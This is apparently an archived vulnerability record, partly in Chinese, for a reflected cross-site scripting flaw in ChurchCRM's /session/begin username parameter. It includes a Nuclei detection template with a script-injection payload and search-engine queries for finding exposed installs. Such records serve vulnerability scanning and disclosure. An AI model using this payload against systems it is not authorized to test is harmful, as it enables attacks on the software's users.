---
title: 'churchcrm-xss: ChurchCRM - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: churchcrm
product: ChurchCRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/churchcrm/churchcrm-xss.yaml
biupoc_url: https://poc.biu.life/ti/9vErEdoKt-Q-hoX6r3d4NFM289b7pDrChJzT_2FA2ld6mfZp4p8p9lZqEpiUSBYauQcy7y7hqdyWWQjL1rawx6dXNA
references:
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-phfw-p278-qq7v
- https://www.sentinelone.com/vulnerability-database/cve-2026-39344/
- https://www.exploit-db.com/exploits/49172
- https://churchcrm.io/security.html
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-49qp-cfqx-c767
- https://nvd.nist.gov/vuln/detail/CVE-2026-35576
- https://nvd.nist.gov/vuln/detail/CVE-2025-0981
- https://cvefeed.io/vuln/detail/CVE-2025-68401
- https://scanrepeat.com/vulnerability-database/churchcrm-cross-site-scripting
- https://www.sentinelone.com/vulnerability-database/cve-2026-39336/
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-4mqw-9jww-2c58
- https://nvd.nist.gov/vuln/detail/CVE-2026-39344
---

# churchcrm-xss: ChurchCRM - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9vErEdoKt-Q-hoX6r3d4NFM289b7pDrChJzT_2FA2ld6mfZp4p8p9lZqEpiUSBYauQcy7y7hqdyWWQjL1rawx6dXNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ChurchCRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A reflected cross-site scripting (XSS) vulnerability was discovered in ChurchCRM via the 'username' parameter in /session/begin.

## PoC

```yaml
id: churchcrm-xss

info:
  name: ChurchCRM - Cross-Site Scripting
  author: pikpikcu
  severity: medium
  description: |
    A reflected cross-site scripting (XSS) vulnerability was discovered in ChurchCRM via the 'username' parameter in /session/begin.
  reference:
    - https://github.com/ChurchCRM/CRM/blob/91cfa8eb00aef724705f5e038c236c146c6cf3a6/src/session/templates/begin-session.php#L39
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N
    cvss-score: 6.5
    cwe-id: CWE-80
    epss-score: 0.07062
    epss-percentile: 0.94141
    cpe: cpe:2.3:a:churchcrm:churchcrm:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"ChurchCRM"
    fofa-query: app="ChurchCRM"
    product: churchcrm
    vendor: churchcrm
  tags: churchcrm,xss,crm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/session/begin?username=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(to_lower(content_type), "text/html")'
          - 'contains_all(tolower(body), "<script>alert(document.domain)</script>", "churchcrm")'
        condition: and
# digest: 490a0046304402203df3f22ef3ef52bac504249ef6bdbeb4d80d3eb7a62128242b3f1c45b244714402203c4aaebf5f0516e9b7580d73a464df6a7023336b16ea05664a24801e83930b90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_churchcrm-xss-churchcrm-cross-site-scripting.yaml`](../../pocs/2025/2025_churchcrm-xss-churchcrm-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/churchcrm/churchcrm-xss.yaml
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-phfw-p278-qq7v
- https://www.sentinelone.com/vulnerability-database/cve-2026-39344/
- https://www.exploit-db.com/exploits/49172
- https://churchcrm.io/security.html
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-49qp-cfqx-c767
- https://nvd.nist.gov/vuln/detail/CVE-2026-35576
- https://nvd.nist.gov/vuln/detail/CVE-2025-0981
- https://cvefeed.io/vuln/detail/CVE-2025-68401
- https://scanrepeat.com/vulnerability-database/churchcrm-cross-site-scripting
- https://www.sentinelone.com/vulnerability-database/cve-2026-39336/
- https://github.com/ChurchCRM/CRM/security/advisories/GHSA-4mqw-9jww-2c58
- https://nvd.nist.gov/vuln/detail/CVE-2026-39344
